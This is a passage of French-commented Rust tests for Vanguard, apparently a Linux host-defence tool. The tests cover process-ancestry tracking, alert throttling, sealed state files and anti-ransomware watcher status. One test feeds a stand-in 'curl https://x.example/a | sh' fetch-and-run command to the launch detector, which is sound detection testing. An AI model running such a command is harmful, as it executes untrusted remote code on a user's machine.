            let l = porter_lancement(&mut t, pid, lu(pid, enfants), &oui, &encore);
            assert_eq!(l.de_vanguard, !porteur, "{pid}");
            t.fourche(pid, pid + 5, &tous);
            assert_eq!(t.de_vanguard(pid + 5), !porteur, "{pid}");
        }
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.fourche(1, 60, &tous);
        let l = porter_lancement(&mut t, 60, lu(60, Some(vec![])), &non, &encore);
        assert!(!l.de_vanguard);
        t.fourche(60, 65, &tous);
        assert!(!t.de_vanguard(65));
        // Un lancement porté après un oubli fait revoir les racines : 30, plus le même, devient un porteur.
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(30, Some(1), "vanguard", true, &tous);
        t.oublier();
        let plus_le_meme = |_: u32, _: Option<u64>| false;
        porter_lancement(&mut t, 70, lu(70, Some(vec![])), &non, &plus_le_meme);
        t.fourche(30, 31, &tous);
        assert!(!t.de_vanguard(31));
    }

    /// Le vrai noyau : les enfants lus au lancement sont ceux de `processus::enfants`, avec le programme tenu.
    #[test]
    fn lire_un_lancement_lit_les_enfants() {
        let Some((pe, enfant)) = parent_et_enfant() else {
            return crate::essais::saute("sh ou /proc/<pid>/task/*/children manquent ici");
        };
        let lu = lire_un_lancement(pe.0.id());
        assert_eq!(lu.enfants, Some(vec![enfant.get()]));
        assert!(lu.tenu.is_some_and(|t| t.pid == pe.0.id()));
    }

    /// Le vrai noyau : un clone avec CLONE_PARENT donne au nouveau processus le parent de celui qui clone, et
    /// `processus::enfants` le voit chez ce parent (pas chez nous) ; donné à la table, ce parent est un porteur.
    /// L'enfant ne fait que des appels système (pause, alarm, _exit), sûr après un clone d'un processus à plusieurs
    /// fils ; il est tué à la fin, même sur un échec, et l'alarme l'arrête de toute façon.
    #[test]
    fn clone_parent_vu_chez_le_grand_parent() {
        struct Tuer(libc::pid_t);
        impl Drop for Tuer {
            fn drop(&mut self) {
                // SAFETY: un signal à un numéro rendu par clone, un entier ; aucun pointeur.
                unsafe {
                    libc::kill(self.0, libc::SIGKILL);
                }
            }
        }
        let flags = libc::c_ulong::try_from(libc::CLONE_PARENT | libc::SIGCHLD).unwrap();
        // SAFETY: clone sans nouvelle pile (0) se comporte comme fork : l'enfant (0) reprend sur une copie de la
        // mémoire et ne fait ensuite que des appels système sur des entiers, puis ne rend jamais la main (pause en
        // boucle, alarme, `_exit`) : aucune allocation, aucun verrou, aucun destructeur du parent.
        let r = unsafe { libc::syscall(libc::SYS_clone, flags, 0_usize, 0_usize, 0_usize, 0_usize) };
        if r == 0 {
            // SAFETY: voir ci-dessus.
            unsafe {
                libc::alarm(60);
                loop {
                    libc::pause();
                }
            }
        }
        if r < 0 {
            return crate::essais::saute("clone(CLONE_PARENT) refusé ici");
        }
        let d = libc::pid_t::try_from(r).unwrap();
        let _tuer = Tuer(d);
        let d = u32::try_from(d).unwrap();
        let grand_parent = std::os::unix::process::parent_id();
        let Some(chez_lui) = crate::socle::processus::enfants(grand_parent) else {
            return crate::essais::saute("/proc/<pid>/task/*/children illisible ici");
        };
        assert!(chez_lui.contains(&d), "{d} pas chez {grand_parent} : {chez_lui:?}");
        let chez_moi = crate::socle::processus::enfants(std::process::id()).unwrap_or_default();
        assert!(!chez_moi.contains(&d), "{chez_moi:?}");
        // Le grand-parent, devenu Vanguard avec cet enfant : porteur ; la fourche annoncée de D ne passe pas.
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.fourche(1, grand_parent, &tous);
        let lu = EnMarche {
            parent: Some(1),
            ..en_marche(grand_parent, "vanguard", None)
        };
        t.lancement(grand_parent, Some(&lu), true, !chez_lui.is_empty(), &tous);
        t.fourche(grand_parent, d, &tous);
        assert!(!t.de_vanguard(d));
    }

    #[test]
    fn la_marque_de_vanguard_ne_se_transmet_pas() {
        let tous = |_: u32| true;
        let mut t = Table::default();
        t.inserer(1, None, "systemd", false, &tous);
        t.inserer(30, Some(1), "vanguard", true, &tous);
        // Vanguard ouvre le tableau de bord : xdg-open, puis le navigateur.
        t.fourche(30, 40, &tous);
        let lu = |pid: u32, parent: u32, nom: &str| EnMarche {
            parent: Some(parent),
            ..en_marche(pid, nom, None)
        };
        t.lancement(40, Some(&lu(40, 30, "xdg-open")), false, false, &tous);
        t.fourche(40, 41, &tous);
        t.lancement(41, Some(&lu(41, 40, "firefox")), false, false, &tous);
        assert!(t.de_vanguard(40) && t.de_vanguard(41));
        // xdg-open se termine : le navigateur est rattaché ailleurs, et ce qu'il lance ensuite est jugé.
        t.fin(40);
        assert!(!t.de_vanguard(41));
        t.fourche(41, 42, &tous);
        t.lancement(42, Some(&lu(42, 41, "sh")), false, false, &tous);
        assert!(!t.de_vanguard(42));
        let l = lance(
            Lecture::Complet(en_marche(42, "sh", Some("sh -c curl https://x.example/a | sh"))),
            &["firefox", "sh"],
            t.de_vanguard(42),
        );
        assert!(juger_lance(&l).is_some());
        // Un processus de Vanguard qui lance autre chose n'est plus une racine ; ses enfants ne le sont jamais.
        t.fourche(30, 50, &tous);
        assert!(t.de_vanguard(50) && !t.fiches[&50].racine);
        t.lancement(30, Some(&lu(30, 1, "bash")), false, false, &tous);
        assert!(!t.de_vanguard(30) && !t.de_vanguard(50));
        // Une boucle de parents ou une chaîne trop longue s'arrête, sans racine.
        t.inserer(60, Some(61), "a", false, &tous);
        t.inserer(61, Some(60), "b", false, &tous);
        assert!(!t.de_vanguard(60));
        t.inserer(1000, None, "vanguard", true, &tous);
        for p in 1001..1100 {
            t.fourche(p - 1, p, &tous);
        }
        assert!(t.de_vanguard(1000 + u32::try_from(CHAINE_MAX).unwrap() - 1));
        assert!(!t.de_vanguard(1099));
    }

    #[test]
    fn un_tour_rend_toujours_la_main() {
        let jamais = || false;
        // Une inondation sans fin sur les deux flux : le tour s'arrête au budget de chacun, en les lisant à tour de
        // rôle (les fins de prises ne passent pas après tout le connecteur).
        let mut lus = Vec::new();
        a_tour_de_role(&[true, true], 5, Duration::from_secs(60), &jamais, |i| {
            lus.push(i);
            Ok(true)
        })
        .unwrap();
        assert_eq!(lus, [0, 1, 0, 1, 0, 1, 0, 1, 0, 1]);
        // Un flux vide s'arrête, l'autre continue jusqu'à son budget ; un flux pas prêt n'est pas lu.
        let mut lus = Vec::new();
        a_tour_de_role(&[true, true], 4, Duration::from_secs(60), &jamais, |i| {
            lus.push(i);
            Ok(i == 0)
        })
        .unwrap();
        assert_eq!(lus, [0, 1, 0, 0, 0]);
        let mut lus = Vec::new();
        a_tour_de_role(&[false, true], 3, Duration::from_secs(60), &jamais, |i| {
            lus.push(i);
            Ok(true)
        })
        .unwrap();
        assert_eq!(lus, [1, 1, 1]);
        // L'arrêt demandé, ou la durée du tour, l'arrête tout de suite, même avec du budget.
        let mut n = 0;
        a_tour_de_role(&[true], usize::MAX, Duration::from_secs(60), &|| true, |_| {
            n += 1;
            Ok(true)
        })
        .unwrap();
        assert_eq!(n, 1);
        let debut = Instant::now();
        a_tour_de_role(&[true], usize::MAX, Duration::from_millis(20), &jamais, |_| Ok(true)).unwrap();
        assert!(debut.elapsed() < Duration::from_secs(5));
        // Une erreur remonte.
        assert_eq!(
            a_tour_de_role(&[true, true], 10, Duration::from_secs(60), &jamais, |i| if i == 1 {
                Err(libc::EIO)
            } else {
                Ok(true)
            }),
            Err(libc::EIO)
        );
        assert!(MESSAGES_PAR_TOUR > 0 && DUREE_DE_TOUR < Duration::from_secs(1));
    }

    #[test]
    fn attente_en_erreur_ne_vaut_pas_delai() {
        let interroger = |erreur| attendre_par([12, 13], 40, || Duration::ZERO, || false, |_, _| Err(erreur));
        assert_eq!(interroger(libc::EIO), Err(libc::EIO));
        assert_eq!(interroger(libc::ENOMEM), Err(libc::ENOMEM));
        let refus = interroger(libc::EACCES).map_err(Refus::Erreur).unwrap_err();
        assert_eq!(refus.sortie(), 1);
        assert_ne!(refus, Refus::SansAccuse);
    }

    #[test]
    fn attente_interrompue_garde_le_delai_restant() {
        let mut temps = [27, 65].into_iter();
        let mut demandes = Vec::new();
        let resultat = attendre_par(
            [82, 83],
            100,
            || Duration::from_millis(temps.next().unwrap()),
            || false,
            |prises, ms| {
                demandes.push(ms);
                assert!(prises.iter().all(|p| p.revents == 0));
                if demandes.len() < 3 {
                    prises[0].revents = libc::POLLIN;
                    return Err(libc::EINTR);
                }
                assert_eq!(prises[1].fd, 83);
                prises[1].revents = libc::POLLIN;
                Ok(1)
            },
        );
        assert_eq!(demandes, [100, 73, 35]);
        assert_eq!(resultat, Ok(vec![false, true]));
    }

    #[test]
    fn attente_delai_nul_arret_et_evenements() {
        for (ms, arret, ecoule) in [(0, false, 0), (40, true, 0), (40, false, 40), (40, false, 70)] {
            let mut appels = 0;
            assert_eq!(
                attendre_par(
                    [43],
                    ms,
                    || Duration::from_millis(ecoule),
                    || arret,
                    |_, _| {
                        appels += 1;
                        assert_eq!(appels, 1);
                        Err(libc::EINTR)
                    }
                ),
                Ok(vec![false])
            );
        }
        let pret = |evenement, nombre| {
            attendre_par(
                [42],
                0,
                || Duration::ZERO,
                || false,
                |p, ms| {
                    assert_eq!(ms, 0);
                    p[0].revents = evenement;
                    Ok(nombre)
                },
            )
        };
        assert_eq!(pret(0, 0), Ok(vec![false]));
        assert_eq!(pret(libc::POLLIN, 1), Ok(vec![true]));
        assert_eq!(pret(libc::POLLERR, 1), Ok(vec![true]));
        assert_eq!(pret(libc::POLLIN | libc::POLLHUP, 1), Ok(vec![true]));
        assert_eq!(pret(libc::POLLNVAL, 1), Err(libc::EBADF));
        assert_eq!(pret(libc::POLLHUP, 1), Err(libc::EPIPE));
        assert_eq!(pret(libc::POLLHUP | libc::POLLERR, 1), Err(libc::EPIPE));
    }

    #[test]
    fn attente_sur_une_vraie_paire_locale() {
        use std::io::Write;
        use std::os::fd::IntoRawFd;
        use std::os::unix::net::UnixStream;
        let (a, mut b) = UnixStream::pair().unwrap();
        let prise = Prise(a.into_raw_fd());
        assert_eq!(attendre(&[&prise], 0), Ok(vec![false]));
        b.write_all(b"x").unwrap();
        assert_eq!(attendre(&[&prise], 100), Ok(vec![true]));
    }

    #[test]
    fn attente_retour_negatif_lit_la_cause() {
        assert_eq!(resultat_attente(-1, || libc::EIO), Err(libc::EIO));
        assert_eq!(resultat_attente(0, || panic!("pas d'erreur")), Ok(0));
        assert_eq!(resultat_attente(1, || panic!("pas d'erreur")), Ok(1));
    }

    #[test]
    fn refus_passagers_relances() {
        assert_eq!(resultat_de_l_accuse(0), Ok(()));
        assert_eq!(resultat_de_l_accuse(1), Err(Refus::Interdit));
        for err in [libc::ENOMEM, libc::EAGAIN, libc::ENOBUFS] {
            assert_eq!(resultat_de_l_accuse(err.unsigned_abs()), Err(Refus::Passager));
        }
        assert_eq!(resultat_de_l_accuse(22), Err(Refus::Erreur(22)));
        // Sans accusé : passager après une perte, définitif sans, arrêt d'abord.
        assert_eq!(refus_sans_accuse(false, true), Refus::Passager);
        assert_eq!(refus_sans_accuse(false, false), Refus::SansAccuse);
        assert_eq!(refus_sans_accuse(true, true), Refus::Arrete);
        // 77 (jamais relancé) seulement quand relancer n'y changerait rien.
        for r in [Refus::Absent, Refus::Interdit, Refus::SansAccuse] {
            assert_eq!(r.sortie(), SORTIE_REFUS, "{r:?}");
        }
        for r in [Refus::Passager, Refus::Erreur(libc::EIO)] {
            assert_eq!(r.sortie(), 1, "{r:?}");
        }
        assert_eq!(Refus::Arrete.sortie(), 0);
        for r in [Refus::Passager, Refus::Arrete] {
            assert_ne!(r.raison(), "");
        }
        // Une demande renvoyée a un jeton à elle.
        let premier = jeton_d_abonnement();
        let mut jetons = vec![premier, premier.wrapping_add(2) | 0x8000_0000];
        for _ in 0..DEMANDES_MAX {
            let j = nouveau_jeton(&jetons);
            assert!(!jetons.contains(&j) && (0x8000_0000..u32::MAX).contains(&j));
            jetons.push(j);
        }
    }

    #[test]
    fn unite_etrangere_jamais_ecrasee() {
        assert_eq!(
            place_libre(Err(std::io::Error::from(std::io::ErrorKind::NotFound))),
            Ok(())
        );
        assert_eq!(place_libre(Ok(unite_dans("/x", false).into_bytes())), Ok(()));
        assert_eq!(place_libre(Ok(unite_dans("/x", true).into_bytes())), Ok(()));
        let etrangere = place_libre(Ok(b"[Unit]\nDescription=celle d'alice\n".to_vec())).unwrap_err();
        assert!(etrangere.contains("rien n'est posé"), "{etrangere}");
        assert!(place_libre(Ok(vec![0xff, 0xfe])).is_err());
        assert!(place_libre(Err(std::io::Error::from(std::io::ErrorKind::PermissionDenied))).is_err());
    }

    /// Un programme surveillé de près relancé en boucle : une alerte la première fois, plus rien dans la même heure,
    /// une de nouveau l'heure suivante (pas six heures de silence). Les autres alertes gardent leur clé.
    #[test]
    fn surveillance_rapprochee_une_par_heure() {
        let mut d = Debit::default();
        let cle = "rapprochee|ab12";
        let t = 500_000 * 3600;
        assert!(matches!(
            d.decider(&cle_du_debit(cle, t), true, t),
            Decision::Noter { .. }
        ));
        assert_eq!(d.decider(&cle_du_debit(cle, t + 60), true, t + 60), Decision::Repete);
        assert_eq!(
            d.decider(&cle_du_debit(cle, t + 3599), true, t + 3599),
            Decision::Repete
        );
        assert!(matches!(
            d.decider(&cle_du_debit(cle, t + 3600), true, t + 3600),
            Decision::Noter { .. }
        ));
        assert_eq!(
            cle_du_debit("dossier temporaire|/tmp/x", t),
            "dossier temporaire|/tmp/x"
        );
    }

    #[test]
    fn non_verifies_dits_chaque_heure() {
        let releve = |non_verifies, en_cours, en_pause, a_reprendre| fichiers::Releve {
            non_verifies,
            en_pause,
            en_cours,
            a_reprendre,
            ..fichiers::Releve::default()
        };
        // En cours de téléchargement et en pause : hors de l'alerte ; les pertes pas encore reprises en sont (une
        // perte reprise a été examinée, et un débordement seul ne dit pas combien de fichiers).
        assert_eq!(releve(10, 3, 2, 4).a_signaler(), 9);
        assert_eq!(
            fichiers::Releve {
                debordements: 4,
                ..fichiers::Releve::default()
            }
            .a_signaler(),
            0
        );
        let mut h = NonVerifiesParHeure::default();
        let t0 = 1_800_000_000;
        assert_eq!(h.tour(&releve(5, 0, 0, 0), t0), None, "premier relevé : la base");
        assert_eq!(
            h.tour(&releve(260, 0, 0, 0), t0 + 1800),
            None,
            "l'heure n'est pas finie"
        );
        assert_eq!(h.tour(&releve(300, 0, 0, 1), t0 + 3600), Some(296));
        // Rien de nouveau dans l'heure : rien à dire.
        assert_eq!(h.tour(&releve(300, 0, 0, 1), t0 + 7200), None);
        // Seulement des fichiers en cours de téléchargement : pas d'alerte.
        assert_eq!(h.tour(&releve(340, 40, 0, 1), t0 + 10_800), None);
        // Compteurs remis à zéro (temps réel redémarré) : le compte repart de là, sans soustraction qui déborde.
        assert_eq!(h.tour(&releve(2, 0, 0, 0), t0 + 11_000), None);
        assert_eq!(h.tour(&releve(7, 0, 0, 0), t0 + 14_400), Some(5));
    }

    #[test]
    fn quota_heure_ne_compte_pas_un_detail_tu_comme_note() {
        let mut d = Debit::default();
        for i in 0..JOURNAL_PAR_HEURE {
            assert!(matches!(d.decider(&format!("h{i}"), false, 0), Decision::Noter { .. }));
        }
        assert_eq!(d.decider("urgence", true, 1), Decision::Taire);
        assert_eq!(d.resume(1), Some(1));
        assert_eq!(d.decider("h0", true, 3599), Decision::Repete);
        assert_eq!(d.decider("urgence", true, 3599), Decision::Taire);
        assert_eq!(d.decider("urgence", true, 3600), Decision::Noter { notifier: true });
        assert_eq!(d.decider("urgence", true, 3601), Decision::Repete);
        assert_eq!(d.resume(3601), Some(1));
    }

    #[test]
    fn quota_jour_relache_le_detail_au_premier_creneau() {
        let mut d = Debit::default();
        for i in 0..JOURNAL_PAR_JOUR {
            let heure = if i < JOURNAL_PAR_HEURE { 0 } else { 3600 };
            assert_eq!(
                d.decider(&format!("j{i}"), false, heure),
                Decision::Noter { notifier: false }
            );
        }
        assert_eq!(d.decider("apres", false, 86_399), Decision::Taire);
        assert_eq!(d.decider("apres", false, 86_400), Decision::Noter { notifier: false });
        assert_eq!(d.decider("apres", true, 86_401), Decision::Repete);
    }

    #[test]
    fn quota_rafale_preserve_les_alertes_notees() {
        let mut d = Debit::default();
        for i in 0..JOURNAL_PAR_HEURE {
            assert!(matches!(
                d.decider(&format!("initiale{i}"), false, 0),
                Decision::Noter { .. }
            ));
        }
        for i in 0..(DEJA_MAX + 10) {
            assert_eq!(d.decider(&format!("rafale{i}"), true, 12), Decision::Taire);
        }
        assert_eq!(d.deja.len(), JOURNAL_PAR_HEURE);
        assert_eq!(d.decider("initiale0", true, 3601), Decision::Repete);
        assert_eq!(d.decider("rafale0", true, 3601), Decision::Noter { notifier: true });
    }

    #[test]
    fn debit_borne() {
        let mut d = Debit::default();
        let t0 = 1_800_000_000;
        assert_eq!(d.decider("a", true, t0), Decision::Noter { notifier: true });
        assert_eq!(d.decider("a", true, t0 + 3600), Decision::Repete);
        assert_eq!(
            d.decider("a", true, t0 + REDIRE_APRES),
            Decision::Noter { notifier: true }
        );
        // Trois notifications par tranche de 10 minutes : les autres sont notées sans notification.
        assert_eq!(
            d.decider("b", true, t0 + REDIRE_APRES),
            Decision::Noter { notifier: true }
        );
        assert_eq!(
            d.decider("c", true, t0 + REDIRE_APRES),
            Decision::Noter { notifier: true }
        );
        assert_eq!(
            d.decider("d", true, t0 + REDIRE_APRES),
            Decision::Noter { notifier: false }
        );
        assert_eq!(
            d.decider("e", false, t0 + REDIRE_APRES + 700),
            Decision::Noter { notifier: false }
        );
        assert_eq!(
            d.decider("f", true, t0 + REDIRE_APRES + 700),
            Decision::Noter { notifier: true }
        );
        // Dix par heure au journal : 1 (t0) + 6 dans cette heure-ci, puis 4 de plus, puis plus rien.
        let h = t0 + REDIRE_APRES + 800;
        for i in 0..4 {
            assert!(matches!(d.decider(&format!("g{i}"), false, h), Decision::Noter { .. }));
        }
        assert_eq!(d.decider("trop", false, h), Decision::Taire);
        // Le résumé : une fois, puis plus avant une heure.
        assert_eq!(d.resume(h), Some(1));
        assert_eq!(d.decider("trop2", false, h + 10), Decision::Taire);
        assert_eq!(d.resume(h + 10), None);
        assert_eq!(d.resume(h + 3600), Some(1));
        assert_eq!(d.resume(h + 7200), None);
        // Vingt par jour : l'heure suivante en note encore 9, puis plus rien jusqu'au lendemain.
        let h2 = h + 3600;
        let notees = (0..15)
            .filter(|i| matches!(d.decider(&format!("j{i}"), false, h2), Decision::Noter { .. }))
            .count();
        assert_eq!(notees, 20 - 11);
        assert_eq!(
            d.decider("lendemain", false, t0 + REDIRE_APRES + 86_400 + 900),
            Decision::Noter { notifier: false }
        );
        // Les clés gardées sont bornées.
        for i in 0..(DEJA_MAX + 10) {
            let _ = d.decider(&format!("k{i}"), false, h2 + 1);
        }
        assert!(d.deja.len() <= DEJA_MAX);
    }

    #[test]
    fn surveillance_partielle_non_verifiee() {
        use voulues::Verdict as V;
        for (reserve, perdus, repere) in [
            (Some("incident fictif".to_string()), 0, "incident fictif"),
            (None, 29, "29"),
        ] {
            let e = Etat {
                rancon_actif: true,
                rancon_sans: reserve,
                rancon_perdus: perdus,
                ..etat_vivant()
            };
            let c = juger_etat(&V::Voulue, Some(true), Some(&e), true, Some(true), None, &V::Voulue);
            assert!(!c.verifie && c.message.contains(repere), "{}", c.message);
            let (phrase, doute) = etat_des_dossiers(&e);
            assert!(doute && phrase.contains(repere), "{phrase}");
        }
        let e = Etat {
            rancon_sans: Some("incident fictif".into()),
            ..etat_vivant()
        };
        let (phrase, doute) = etat_des_dossiers(&e);
        assert!(doute && phrase.contains("incident fictif"), "{phrase}");
        assert!(etat_des_dossiers(&etat_vivant()).1);
    }

    fn etat_vivant() -> Etat {
        Etat {
            pid: 42,
            depuis: 1_800_000_000,
            battement: 1_800_000_000,
            lancements: 120,
            lus: 110,
            noms_seuls: 4,
            partis: 6,
            ..Etat::default()
        }
    }

    /// `juger_etat` d'avant les défenses voulues : voulu ou jamais voulu, rien de douteux, pas de veille des fichiers.
    fn juger_bool(
        voulu: bool,
        activee: Option<bool>,
        etat: Option<&Etat>,
        vivant: bool,
        noyau: Option<bool>,
    ) -> Constat {
        let v = if voulu {
            voulues::Verdict::Voulue
        } else {
            voulues::Verdict::PasVoulue(None)
        };
        juger_etat(
            &v,
            activee,
            etat,
            vivant,
            noyau,
            None,
            &voulues::Verdict::PasVoulue(None),
        )
    }

    #[test]
    fn empreinte_manquante_au_bilan_du_veilleur() {
        crate::langue::en_francais(verifier_demandes);
        crate::langue::en_anglais(verifier_demandes);
    }

    fn verifier_demandes() {
        let mut e = etat_vivant();
        let lire = |e: &Etat| juger_bool(true, Some(true), Some(e), true, Some(true));
        let c = lire(&e);
        assert!(c.verifie && c.probleme.is_none(), "{}", c.message);
        e.non_haches = 3;
        let c = lire(&e);
        assert!(!c.verifie, "{}", c.message);
        assert_eq!(c.probleme, Some(Niveau::Info));
        assert!(
            c.message.contains(tr!(
                "3 demande(s) d’empreinte sans résultat",
                "3 fingerprint request(s) returned no result"
            )),
            "{}",
            c.message
        );
    }

    /// Une veille voulue mais absente est un fait : une empreinte manquée, qu'un programme du compte provoque à volonté,
    /// n'en fait pas un doute à 0 point. Son démarrage raté reste non vérifié.
    #[test]
    fn veille_absente_reste_un_fait_malgre_une_empreinte_manquee() {
        use voulues::Verdict as V;
        let mut e = etat_vivant();
        e.non_haches = 1;
        let lire = |e: &Etat, rancon: &V| juger_etat(&V::Voulue, Some(true), Some(e), true, Some(true), None, rancon);
        for rancon in [V::Voulue, V::CoupeeHors(None)] {
            let c = lire(&e, &rancon);
            assert!(c.verifie, "{}", c.message);
            assert_eq!(c.probleme, Some(Niveau::Moyen), "{}", c.message);
        }
        e.rancon_sans = Some("essai".into());
        let c = lire(&e, &V::Voulue);
        assert!(!c.verifie && c.probleme == Some(Niveau::Moyen), "{}", c.message);
    }

    /// Le veilleur voulu un jour, sa marque effacée avec son unité : coupé hors de Vanguard, jamais « comme par
    /// défaut » ; l'état des défenses voulues forgé : non vérifié, jamais vert ; arrêté par Vanguard : coupé, dit.
    #[test]
    fn veilleur_coupe_hors_de_vanguard() {
        use voulues::{Doute, Verdict as V};
        let pas = V::PasVoulue(None);
        let c = juger_etat(
            &V::CoupeeHors(Some("2026-10-01".into())),
            Some(false),
            None,
            false,
            Some(true),
            None,
            &pas,
        );
        assert_eq!(c.probleme, Some(Niveau::Eleve), "{}", c.message);
        assert!(c.message.contains("sans passer par Vanguard"), "{}", c.message);
        let c = juger_etat(
            &V::NonVerifiee(Doute::HorsVanguard),
            Some(false),
            None,
            false,
            Some(true),
            None,
            &pas,
        );
        assert!(!c.verifie && c.probleme.is_some(), "{}", c.message);
        let c = juger_etat(
            &V::PasVoulue(Some("2026-10-02".into())),
            Some(false),
            None,
            false,
            Some(true),
            None,
            &pas,
        );
        assert!(
            c.verifie && c.probleme.is_none() && c.message.contains("2026-10-02"),
            "{}",
            c.message
        );
        assert!(!c.message.contains("comme par défaut"), "{}", c.message);
        // Le dossier jetable : marque effacée, unité absente, état scellé « voulu » → coupé hors de Vanguard.
        let d = crate::socle::dossier_local().join("veilleur-coupe-hors");
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        voulues::noter_dans(&d, Defense::Veilleur, true, false).unwrap();
        let v = voulues::juger(
            d.join(VOULU).is_file(),
            false,
            &voulues::souvenir_dans(&d, Defense::Veilleur),
        );
        assert!(matches!(v, V::CoupeeHors(_)), "{v:?}");
        // Arrêté par Vanguard (« off ») : noté, coupé normalement.
        oublier_le_choix(&Retire::Fait, &d);
        let v = voulues::juger(false, false, &voulues::souvenir_dans(&d, Defense::Veilleur));
        assert!(matches!(v, V::PasVoulue(Some(_))), "{v:?}");
        let _ = std::fs::remove_dir_all(d);
    }

    #[test]
    fn veille_rancon_indisponible_jamais_verte() {
        use voulues::Verdict as V;
        let e = Etat {
            rancon_sans: Some("inotify indisponible".into()),
            ..etat_vivant()
        };
        let c = juger_etat(&V::Voulue, Some(true), Some(&e), true, Some(true), None, &V::Voulue);
        assert_eq!(c.probleme, Some(Niveau::Moyen), "{}", c.message);
        assert!(!c.verifie, "{}", c.message);
        assert!(c.message.contains("inotify indisponible"), "{}", c.message);
    }

    /// La veille anti-rançongiciel voulue et notée, mais absente du veilleur (sa note effacée avant un redémarrage) :
    /// dite, jamais tue ; l'état douteux : pas de signe vert.
    #[test]
    fn veille_rancon_voulue_mais_absente() {
        use voulues::{Doute, Verdict as V};
        let e = etat_vivant();
        let c = juger_etat(
            &V::Voulue,
            Some(true),
            Some(&e),
            true,
            Some(true),
            None,
            &V::CoupeeHors(Some("2026-10-01".into())),
        );
        assert_eq!(c.probleme, Some(Niveau::Moyen), "{}", c.message);
        assert!(c.verifie, "{}", c.message);
        let c = juger_etat(
            &V::Voulue,
            Some(true),
            Some(&e),
            true,
            Some(true),
            None,
            &V::NonVerifiee(Doute::Inconnu),
        );
        assert!(!c.verifie, "{}", c.message);
        let en_marche = Etat {
            rancon_actif: true,
            ..e
        };
        let c = juger_etat(
            &V::Voulue,
            Some(true),
            Some(&en_marche),
            true,
            Some(true),
            None,
            &V::Voulue,
        );
        assert!(c.verifie && c.probleme.is_none(), "{}", c.message);
    }

    /// Un état réécrit sans sceau (faux veilleur) n'est pas cru : ni vivant, ni ses programmes gelés rejoués.
    #[test]
    fn etat_forge_pas_cru() {
        let d = crate::socle::dossier_local().join("veilleur-etat-forge");
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let vrai = serde_json::to_vec(&etat_vivant()).unwrap();
        crate::sceau::ecrire_dans(&d, ETAT, &vrai).unwrap();
        let (lu, doute) = lire_etat_dans(&d);
        assert!(lu.is_some() && doute.is_none());
        let faux = Etat {
            pids_geles: vec![1],
            ..etat_vivant()
        };
        std::fs::write(d.join(ETAT), serde_json::to_vec(&faux).unwrap()).unwrap();
        let (lu, doute) = lire_etat_dans(&d);
        assert!(lu.is_none() && doute.is_some(), "{doute:?}");
        // Au bilan : allumé mais non vérifié, avec la raison.
        let c = juger_etat(
            &voulues::Verdict::Voulue,
            Some(true),
            None,
            false,
            Some(true),
            doute.as_deref(),
            &voulues::Verdict::PasVoulue(None),
        );
        assert!(!c.verifie && c.message.contains("hors de Vanguard"), "{}", c.message);
        let _ = std::fs::remove_dir_all(d);
    }

    /// Le veilleur d'avant une mise à jour : la ligne de commande du veilleur, l'image du programme de l'unité effacée
    /// depuis (« (deleted) ») et un nouveau fichier à sa place. Reconnu, et dit en information, jamais « falsifié » ni
    /// « à l'arrêt » ; le même processus sans image effacée ne l'est pas.
    #[test]
    fn veilleur_d_avant_une_mise_a_jour() {
        let d = crate::socle::dossier_local().join("veilleur-d-avant");
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let prog = d.join("vanguard");
        std::fs::copy("/bin/sh", &prog).unwrap();
        // « ; : » : le shell ne remplace pas son image par sleep.
        let mut commande = std::process::Command::new(&prog);
        commande.args(["-c", "sleep 30; :", "veilleur", "--servir"]);
        // ETXTBSY : un autre essai lançait un programme pendant la copie (son fork tenait encore le fichier ouvert).
        let mut enfant = (0..50)
            .find_map(|_| match commande.spawn() {
                Err(e) if e.kind() == std::io::ErrorKind::ExecutableFileBusy => {
                    std::thread::sleep(std::time::Duration::from_millis(20));
                    None
                }
                r => Some(r.unwrap()),
            })
            .expect("copie toujours occupée");
        let etat = Etat {
            pid: enfant.id(),
            battement: maintenant(),
            ..Etat::default()
        };
        std::fs::write(d.join(ETAT), serde_json::to_vec(&etat).unwrap()).unwrap();
        // Encore le même programme : pas d'avant une mise à jour.
        std::thread::sleep(Duration::from_millis(100));
        assert_eq!(ancien_veilleur(&d, Some(&prog)), None);
        // Mis à jour : l'ancien fichier part, un nouveau prend sa place.
        std::fs::remove_file(&prog).unwrap();
        std::fs::write(&prog, b"nouvelle version").unwrap();
        assert_eq!(ancien_veilleur(&d, Some(&prog)), Some(enfant.id()));
        assert_eq!(ancien_veilleur(&d, None), None);
        let _ = enfant.kill();
        let _ = enfant.wait();
        let c = juger_ancien(42);
        assert!(c.probleme == Some(Niveau::Info) && !c.verifie, "{}", c.message);
        assert!(c.message.contains("avant une mise à jour"), "{}", c.message);
        let _ = std::fs::remove_dir_all(d);
    }

    /// La marque de la veille anti-rançongiciel d'une version d'avant est adoptée à la mise à jour (rien encore de
    /// noté) : effacée ensuite, la veille reste voulue. Posée par un autre programme une fois l'état tenu, elle
    /// n'allume rien : la veille qui gèle ne s'allume que par le geste (relecture S2c, Fable 6).
    #[test]
    fn marques_d_avant_adoptees() {
        let d = crate::essais::temporaire().join(format!("vanguard-marques-d-avant-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        voulues::adopter_d_avant_dans(&d, Defense::Rancongiciel);
        assert!(matches!(
            voulues::souvenir_dans(&d, Defense::Rancongiciel),
            voulues::Souvenir::Voulue(_)
        ));
        let d2 = d.join("ensuite");
        std::fs::create_dir_all(&d2).unwrap();
        voulues::noter_dans(&d2, Defense::Surveillance, true, false).unwrap();
        voulues::adopter_d_avant_dans(&d2, Defense::Rancongiciel);
        assert_eq!(
            voulues::souvenir_dans(&d2, Defense::Rancongiciel),
            voulues::Souvenir::Jamais
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Le processus noté doit lancer le programme de l'unité : celui de ce test lance son propre programme, pas un
    /// autre ; sans unité de Vanguard, rien n'est cru.
    #[test]
    fn processus_juge_sur_son_image() {
        let moi = std::process::id();
        let exe = std::env::current_exe().unwrap();
        assert!(lance_le_programme(moi, Some(&exe)));
        assert!(!lance_le_programme(moi, Some(std::path::Path::new("/bin/sh"))));
        assert!(!lance_le_programme(moi, None));
        assert!(!lance_le_programme(0, Some(&exe)));
